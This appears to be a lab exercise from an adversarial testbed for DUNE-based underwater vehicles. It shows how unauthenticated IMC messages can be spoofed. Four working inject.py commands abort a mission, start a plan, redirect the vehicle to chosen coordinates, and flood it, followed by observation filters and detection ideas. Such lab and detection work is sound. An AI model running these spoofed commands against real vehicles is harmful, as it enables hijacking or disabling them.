# 04 — Command injection

## Real-world threat

An attacker on the same network (or RF channel) sends PlanControl or
Goto messages to the vehicle. DUNE executes whatever it receives — no
handshake, no session token, no source validation. The attacker can
abort a mission, redirect the vehicle to arbitrary coordinates, or
flood it with conflicting commands.

Solnor et al. (2022, JFR) demonstrated this in field experiments:
a laptop on the same WiFi sent PlanControl messages that overrode
the legitimate operator's commands.

PlanControl (mgid 559) fields: type (request=0, reply=1), op
(start=0, stop=1), request_id, plan_id, flags, arg, info.
All plaintext. Source address is whatever the sender puts in the
header.


## Discover the vehicle's IMC address

```bash
tshark -i vmbr1 -Y 'imc.mgid == 350' -c 3 -T fields -e imc.src
```

Typically `0x00D1` for lauv-simulator-1.


## Attack 1 — abort current mission

Run from shore VM, Proxmox host, or any machine on labnet:

```bash
cd adversarial/scripts
python3 inject.py --target 10.10.10.11:6002 --src 0x4000 \
  plancontrol --op stop --plan-id ""
```

`0x4000` impersonates a CCU (ground station). DUNE stops whatever
plan is running.


## Attack 2 — start a plan

If the vehicle has a plan stored (uploaded earlier via PlanDB):

```bash
python3 inject.py --target 10.10.10.11:6002 --src 0x4000 \
  plancontrol --op start --plan-id "my-plan"
```


## Attack 3 — direct Goto

Redirect the vehicle to arbitrary coordinates without uploading a
plan:

```bash
python3 inject.py --target 10.10.10.11:6002 --src 0x4000 \
  goto --lat 38.7223 --lon -9.1393 --depth 0 --speed 1.5
```

On a real vehicle, this sends it to Lisbon.


## Attack 4 — command flood

Disrupt mission execution by toggling start/stop at high rate:

```bash
python3 inject.py --target 10.10.10.11:6002 --src 0x4000 --rate 10 \
  plancontrol --op start --plan-id "x"
```


## Observe

DUNE logs show plan state transitions:

```bash
ssh vehicle-1 'journalctl -u dune -f' | grep -i plan
```

Neptus shows the plan state changing in the console. Wireshark:

```
imc.mgid == 559
```

Filter by source to separate legitimate commands from injected ones:

```
imc.mgid == 559 && imc.src != 0x5841
```


## Detection

- Source address allowlisting for PlanControl messages
- Command rate monitoring (normal rate: ~0.01/s; attack: 10+/s)
- Unexpected plan state transitions (plan stops without operator input)
- Cross-reference PlanControl source with known Announce addresses
